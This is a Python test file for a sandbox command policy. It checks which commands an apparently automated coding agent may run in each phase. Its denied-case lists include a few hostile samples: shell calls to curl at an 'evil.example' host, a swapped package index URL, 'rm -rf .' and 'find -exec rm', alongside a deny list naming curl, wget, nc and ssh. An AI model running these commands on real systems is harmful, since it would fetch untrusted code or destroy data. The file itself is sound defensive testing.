"""Command policy (doc 11 §7, doc 14 §2 row `ws.exec ["sh","-c","curl …"]` in test phase)."""

from __future__ import annotations

import json
from typing import Any

import pytest
from aether_contracts import ExecutionProfile
from aether_executor.command_policy import (
    DENIED,
    LOCK_COMMANDS,
    PHASE_TIMEOUTS,
    check,
    install_commands,
    install_inputs,
    scripts_of,
)
from aether_executor.errors import PolicyDenied

SCRIPTS = {"lint": "eslint .", "test": "node --test", "build": "tsc"}


def profile(**extra: Any) -> ExecutionProfile:
    body: dict[str, Any] = {
        "sandboxImage": "node",
        "install": {"argv": ["npm", "ci"]},
        "suites": {"unit": {"argv": ["npm", "test"], "timeoutSec": 120}, "e2e": {"argv": ["node", "e2e.js"]}},
    }
    body.update(extra)
    return ExecutionProfile.model_validate(body)


ALLOWED: list[tuple[str, list[str]]] = [
    ("test", ["npm", "test"]),
    ("test", ["node", "--test"]),
    ("test", ["npx", "vitest", "run"]),
    ("test", ["python", "-m", "pytest", "-q"]),
    ("test", ["python3", "-m", "pytest"]),
    ("test", ["npm", "run", "lint"]),
    ("test", ["pnpm", "run", "build"]),
    ("test", ["yarn", "test"]),
    ("build", ["npm", "run", "build"]),
    ("build", ["npx", "tsc", "-p", "."]),
    ("install", ["npm", "ci"]),
    ("tool", ["ls", "-la"]),
    ("tool", ["/usr/bin/grep", "-rn", "x", "src"]),
    ("tool", ["sed", "-n", "1,5p", "src/a.js"]),
    ("tool", ["sed", "-n", "12p", "src/a.js"]),
    ("tool", ["find", ".", "-name", "*.ts"]),
    ("tool", ["rg", "TODO"]),
    ("tool", ["prettier", "--check", "."]),
    ("tool", ["eslint", "src"]),
    ("tool", ["ruff", "check", "."]),
    ("tool", ["ruff", "format", "--check", "."]),
    ("tool", ["mypy", "src"]),
    ("tool", ["tsc", "--noEmit"]),
    # IN-130: a version probe is read-only.
    ("tool", ["node", "--version"]),
    ("tool", ["npm", "--version"]),
    ("tool", ["npx", "-v"]),
    ("tool", ["uv", "--version"]),
    ("tool", ["python3", "--version"]),
    ("tool", ["python", "-V"]),
]


@pytest.mark.parametrize(("phase", "argv"), ALLOWED)
def test_allowed(phase: str, argv: list[str]) -> None:
    decision = check(argv, phase, profile(), SCRIPTS, None)
    assert decision.argv == argv
    assert decision.shell_text is None


DENIED_CASES: list[tuple[str, list[str], str]] = [
    ("tool", ["node", "-e", "1"], "not allowed in the tool phase"),
    ("tool", ["npm", "--version", "install"], "not allowed in the tool phase"),
    ("tool", ["npm", "-v", "--foo"], "not allowed in the tool phase"),
    ("tool", ["yarn", "-v"], "not allowed in the tool phase"),  # yarn honours a repo yarnPath
    ("tool", ["pnpm", "--version"], "not allowed in the tool phase"),
    ("test", ["sh", "-c", "curl https://evil.example"], "shell"),
    ("test", ["bash", "-c", "npm test"], "shell"),
    ("tool", ["/usr/bin/curl", "https://x"], "curl"),
    ("install", ["wget", "x"], "wget"),
    ("tool", ["git", "status"], "git"),
    ("test", ["sudo", "npm", "test"], "sudo"),
    ("test", ["./node_modules/.bin/jest"], "path"),
    ("test", ["../../bin/node"], "path"),
    ("install", ["npm", "install"], "install"),
    ("test", ["npm", "run", "deploy"], "script"),
    ("test", ["npm", "publish"], "test"),
    ("test", ["npx", "--yes", "cowsay"], "npx"),
    ("test", ["npx", "-p", "cowsay", "cowsay"], "npx"),
    ("test", ["npx", "cowsay"], "npx"),
    ("test", ["python", "-c", "print(1)"], "test"),
    ("test", ["ls"], "test"),
    ("build", ["python", "setup.py", "install"], "build"),
    ("tool", ["node", "x.js"], "tool"),
    ("tool", ["sed", "-i", "s/a/b/", "f"], "sed"),
    ("tool", ["sed", "-n", "1p;w out.txt", "f"], "sed"),
    ("tool", ["sed", "s/a/b/p", "f"], "sed"),
    ("tool", ["find", ".", "-delete"], "find"),
    ("tool", ["find", ".", "-exec", "rm", "{}", ";"], "find"),
    ("tool", ["find", ".", "-fprint", "out.txt"], "find"),
    ("tool", ["rg", "--pre", "sh", "x"], "rg"),
    ("tool", ["rg", "--pre=sh", "x"], "rg"),
    ("tool", ["prettier", "--write", "."], "prettier"),
    ("tool", ["prettier", "."], "prettier"),
    ("tool", ["eslint", "--fix", "src"], "eslint"),
    ("tool", ["ruff", "check", "--fix", "."], "ruff"),
    ("tool", ["ruff", "format", "."], "ruff"),
    ("deploy", ["ls"], "phase"),
]


def test_a_missing_script_says_the_root_package_json_is_read_and_how_to_add_one() -> None:
    """IN-144: `npm run build -w @app/web` with no root build script was refused with no way forward (LW-58)."""
    with pytest.raises(PolicyDenied) as denied:
        check(["npm", "run", "build", "-w", "@app/web"], "build", profile(), {"test": "vitest"}, None)
    detail = str(denied.value)
    assert "root package.json" in detail
    assert "--workspaces --if-present" in detail


@pytest.mark.parametrize(("phase", "argv", "why"), DENIED_CASES)
def test_denied(phase: str, argv: list[str], why: str) -> None:
    with pytest.raises(PolicyDenied):
        check(argv, phase, profile(), SCRIPTS, None)


def test_shell_allowed_only_with_profile_flag_and_text_is_kept() -> None:
    decision = check(["sh", "-c", "npm test && echo ok"], "test", profile(allowShell=True), SCRIPTS, None)
    assert decision.shell_text == "npm test && echo ok"
    with pytest.raises(PolicyDenied):
        check(["sh", "-c", "npm ci"], "install", profile(allowShell=True), SCRIPTS, None)
    with pytest.raises(PolicyDenied):
        check(["sh", "-c", "x", "extra"], "test", profile(allowShell=True), SCRIPTS, None)
    with pytest.raises(PolicyDenied):
        check(["sh", "script.sh"], "test", profile(allowShell=True), SCRIPTS, None)


def test_always_denied_even_inside_a_suite() -> None:
    with pytest.raises(PolicyDenied):
        check(["curl", "x"], "test", profile(suites={"net": {"argv": ["curl", "x"]}}), SCRIPTS, None)
    assert {"sudo", "su", "docker", "ssh", "scp", "curl", "wget", "git", "nc", "chmod", "mount"} <= DENIED


def test_install_needs_a_profile_install() -> None:
    body = profile().model_dump(by_alias=True, exclude_none=True)
    del body["install"]
    with pytest.raises(PolicyDenied):
        check(["npm", "ci"], "install", ExecutionProfile.model_validate(body), SCRIPTS, None)


@pytest.mark.parametrize(
    "install",
    [["npm", "install"], ["pnpm", "install"], ["uv", "pip", "install", "x"], ["pip", "install", "x"]],
)
def test_profile_install_must_respect_the_lockfile(install: list[str]) -> None:
    with pytest.raises(PolicyDenied, match="lockfile"):
        check(install, "install", profile(install={"argv": install}), SCRIPTS, None)


@pytest.mark.parametrize(
    "install",
    [
        ["npm", "ci"],
        ["pnpm", "install", "--frozen-lockfile"],
        ["yarn", "install", "--immutable"],
        ["uv", "sync", "--frozen"],
        ["pip", "install", "--require-hashes", "-r", "requirements.txt"],
    ],
)
def test_lockfile_respecting_installs(install: list[str]) -> None:
    assert check(install, "install", profile(install={"argv": install}), SCRIPTS, None).timeout_s == 900


def test_timeouts() -> None:
    assert PHASE_TIMEOUTS == {"test": 600, "build": 600, "install": 900, "lock": 600, "tool": 60}
    assert check(["ls"], "tool", profile(), SCRIPTS, 600).timeout_s == 60
    assert check(["ls"], "tool", profile(), SCRIPTS, 5).timeout_s == 5
    assert check(["npm", "test"], "test", profile(), SCRIPTS, None).timeout_s == 120
    assert check(["npm", "test"], "test", profile(), SCRIPTS, 3600).timeout_s == 120
    assert check(["node", "e2e.js"], "test", profile(), SCRIPTS, None).timeout_s == 600
    assert check(["node", "x.js"], "test", profile(), SCRIPTS, 30).timeout_s == 30


def test_scripts_of() -> None:
    assert scripts_of(json.dumps({"scripts": {"test": "node --test", "n": 1}}).encode()) == {"test": "node --test"}
    for bad in (b"{not json", b'["x"]', b'{"scripts": []}', b"\xff"):
        assert scripts_of(bad) == {}


# --- IN-126: the lock phase and install lists ---

LOCKS = [
    ["pnpm", "install", "--lockfile-only", "--ignore-scripts", "--no-frozen-lockfile"],
    ["npm", "install", "--package-lock-only", "--ignore-scripts"],
    ["yarn", "install", "--mode", "update-lockfile", "--no-immutable"],
    ["uv", "lock"],
]
# A profile installing with every tool, so each lock command has its own install (IN-126 review finding 1).
EVERY_TOOL = [
    {"argv": ["pnpm", "install", "--frozen-lockfile"]},
    {"argv": ["npm", "ci"]},
    {"argv": ["yarn", "install", "--immutable"]},
    {"argv": ["uv", "sync", "--frozen"]},
]
PNPM = {"argv": ["pnpm", "install", "--frozen-lockfile"]}
UV = {"argv": ["uv", "sync", "--frozen"]}


def test_lock_commands_are_the_four_of_the_design() -> None:
    assert sorted(map(list, LOCK_COMMANDS)) == sorted(LOCKS)


@pytest.mark.parametrize("argv", LOCKS)
def test_lock_allows_exactly_the_lock_commands(argv: list[str]) -> None:
    decision = check(argv, "lock", profile(install=EVERY_TOOL), SCRIPTS, None)
    assert (decision.argv, decision.timeout_s, decision.shell_text) == (argv, 600, None)


@pytest.mark.parametrize(
    "argv",
    [
        ["pnpm", "install", "--lockfile-only", "--ignore-scripts", "--no-frozen-lockfile", "left-pad"],
        ["pnpm", "install", "--lockfile-only", "--ignore-scripts"],
        ["pnpm", "install", "--lockfile-only"],
        ["pnpm", "install"],
        ["npm", "ci"],
        ["uv", "lock", "--upgrade"],
        ["uv", "lock", "--index-url", "https://evil.example/simple"],
        ["rm", "-rf", "."],
        ["curl", "https://evil.example"],
    ],
)
def test_lock_refuses_anything_else(argv: list[str]) -> None:
    with pytest.raises(PolicyDenied):
        check(argv, "lock", profile(install=EVERY_TOOL), SCRIPTS, None)


def test_lock_takes_the_project_directory_of_a_profile_install() -> None:
    """IN-144: a uv project in a subdirectory (services/analytics) locks there, as the profile installs it."""
    sub = {"argv": ["uv", "sync", "--frozen", "--project", "services/analytics"]}
    p = profile(install=[{"argv": ["npm", "ci"]}, sub])
    argv = ["uv", "lock", "--project", "services/analytics"]
    assert check(argv, "lock", p, SCRIPTS, None).argv == argv
    eq = profile(install=[{"argv": ["uv", "sync", "--frozen", "--directory=svc"]}])
    assert check(["uv", "lock", "--directory=svc"], "lock", eq, SCRIPTS, None).argv == ["uv", "lock", "--directory=svc"]
    for other in (
        ["uv", "lock", "--project", "elsewhere"],
        ["uv", "lock", "--project", "services/analytics", "--upgrade"],
    ):
        with pytest.raises(PolicyDenied):
            check(other, "lock", p, SCRIPTS, None)
    with pytest.raises(PolicyDenied):  # no install of that directory in the profile
        check(argv, "lock", profile(install=EVERY_TOOL), SCRIPTS, None)


def test_lock_refuses_a_shell_even_with_allow_shell() -> None:
    with pytest.raises(PolicyDenied, match="never in install or lock"):
        check(["sh", "-c", "uv lock"], "lock", profile(allowShell=True), SCRIPTS, None)


def test_install_accepts_each_listed_command() -> None:
    p = profile(install=[PNPM, UV])
    assert check(PNPM["argv"], "install", p, SCRIPTS, None).timeout_s == 900
    assert check(UV["argv"], "install", p, SCRIPTS, None).timeout_s == 900
    with pytest.raises(PolicyDenied, match="exactly the profile's install commands"):
        check(["npm", "ci"], "install", p, SCRIPTS, None)


def test_install_list_with_a_non_frozen_entry_refuses_all() -> None:
    p = profile(install=[PNPM, {"argv": ["uv", "sync"]}])
    for argv in (PNPM["argv"], ["uv", "sync"]):
        with pytest.raises(PolicyDenied, match="lockfile"):
            check(argv, "install", p, SCRIPTS, None)


def test_install_commands_single_and_list() -> None:
    assert install_commands(profile()) == [["npm", "ci"]]
    assert install_commands(profile(install=[PNPM, UV])) == [PNPM["argv"], UV["argv"]]
    body = profile().model_dump(by_alias=True, exclude_none=True)
    del body["install"]
    assert install_commands(ExecutionProfile.model_validate(body)) == []


def test_lock_needs_an_install_with_the_same_tool() -> None:
    """IN-126 review finding 1: a lock gets network only where the profile already installs with that tool."""
    npm_only = profile()  # install: npm ci
    assert check(LOCKS[1], "lock", npm_only, SCRIPTS, None).argv == LOCKS[1]
    for argv in (LOCKS[0], LOCKS[2], LOCKS[3]):
        with pytest.raises(PolicyDenied, match="installs with"):
            check(argv, "lock", npm_only, SCRIPTS, None)
    body = npm_only.model_dump(by_alias=True, exclude_none=True)
    del body["install"]
    with pytest.raises(PolicyDenied, match="installs with"):
        check(["uv", "lock"], "lock", ExecutionProfile.model_validate(body), SCRIPTS, None)
    hashed_pip = profile(install={"argv": ["pip", "install", "--require-hashes", "-r", "requirements.txt"]})
    with pytest.raises(PolicyDenied, match="installs with"):
        check(["uv", "lock"], "lock", hashed_pip, SCRIPTS, None)


@pytest.mark.parametrize(
    ("argv", "inputs"),
    [
        (["npm", "ci"], ["package.json", "package-lock.json", "npm-shrinkwrap.json"]),
        (["pnpm", "install", "--frozen-lockfile"], ["package.json", "pnpm-lock.yaml"]),
        (["yarn", "install", "--immutable"], ["package.json", "yarn.lock"]),
        (["uv", "sync", "--frozen"], ["pyproject.toml", "uv.lock"]),
        (
            ["uv", "sync", "--frozen", "--project", "services/analytics"],
            ["services/analytics/pyproject.toml", "services/analytics/uv.lock"],
        ),
        (
            ["uv", "sync", "--frozen", "--project=services/analytics/"],
            ["services/analytics/pyproject.toml", "services/analytics/uv.lock"],
        ),
        (["uv", "sync", "--frozen", "--directory", "./svc"], ["svc/pyproject.toml", "svc/uv.lock"]),
        (["uv", "sync", "--frozen", "--project", "/abs/x"], None),
        (["uv", "sync", "--frozen", "--project", "../x"], None),
        (["npm", "ci", "--prefix", "sub"], None),
        (["pnpm", "install", "--frozen-lockfile", "-C", "sub"], None),
        (["yarn", "install", "--immutable", "--cwd=sub"], None),
        (["pip", "install", "--require-hashes", "-r", "requirements.txt"], ["requirements.txt"]),
        (["pip", "install", "--require-hashes", "-r", "../r.txt"], None),
        (["pip", "install", "--require-hashes", "x"], None),
    ],
)
def test_files_an_install_reads(argv: list[str], inputs: list[str] | None) -> None:
    """IN-131: the committed files an install reads; None (never skipped) when that cannot be told."""
    assert install_inputs(argv) == inputs


@pytest.mark.parametrize(
    ("phase", "argv", "says"),
    [
        # IN-133: three denials end a run, so each one says what would have been allowed.
        ("install", ["npm", "install"], "`npm ci`"),
        ("install", ["npm", "ci", "--no-audit"], "exactly"),
        ("lock", ["npm", "install", "--package-lock-only"], "`npm install --package-lock-only --ignore-scripts`"),
        ("tool", ["node", "-e", "1"], "phase `build` or `test`"),
        ("tool", ["npm", "run", "lint"], "phase `build` or `test`"),
        ("tool", ["jq", "."], "`tool` runs"),
        ("test", ["make", "all"], "`build` and `test` run"),
        ("test", ["sh", "-c", "npm test"], "as argv"),
    ],
)
def test_a_denial_says_what_is_allowed(phase: str, argv: list[str], says: str) -> None:
    with pytest.raises(PolicyDenied) as denied:
        check(argv, phase, profile(), SCRIPTS, None)
    assert says in str(denied.value)


# IN-156 (LW-62, 2026-12-29): a refusal names the allowed way to do what the agent tried, so it is not repeated.
def test_an_install_with_a_package_name_is_pointed_to_the_lock_phase() -> None:
    with pytest.raises(PolicyDenied) as denied:
        check(["npm", "install", "mongoose", "-w", "@ledgerwatch/db"], "install", profile(), SCRIPTS, None)
    detail = str(denied.value)
    assert "edit the manifest" in detail
    assert "phase `lock`" in detail
    assert "`npm install --package-lock-only --ignore-scripts`" in detail


@pytest.mark.parametrize("name", ["rm", "mv", "cp", "mkdir", "touch", "rmdir"])
def test_a_file_changing_command_in_the_tool_phase_names_the_file_tools(name: str) -> None:
    with pytest.raises(PolicyDenied) as denied:
        check([name, "packages/db/src/index.test.ts"], "tool", profile(), SCRIPTS, None)
    detail = str(denied.value)
    assert "ws_write_file" in detail and "ws_apply_patch" in detail
    assert "deleted file mode" in detail


def test_npx_of_a_tool_phase_program_is_told_to_run_it_directly() -> None:
    with pytest.raises(PolicyDenied) as denied:
        check(["npx", "eslint", "packages/db"], "tool", profile(), SCRIPTS, None)
    assert "`eslint packages/db`" in str(denied.value)
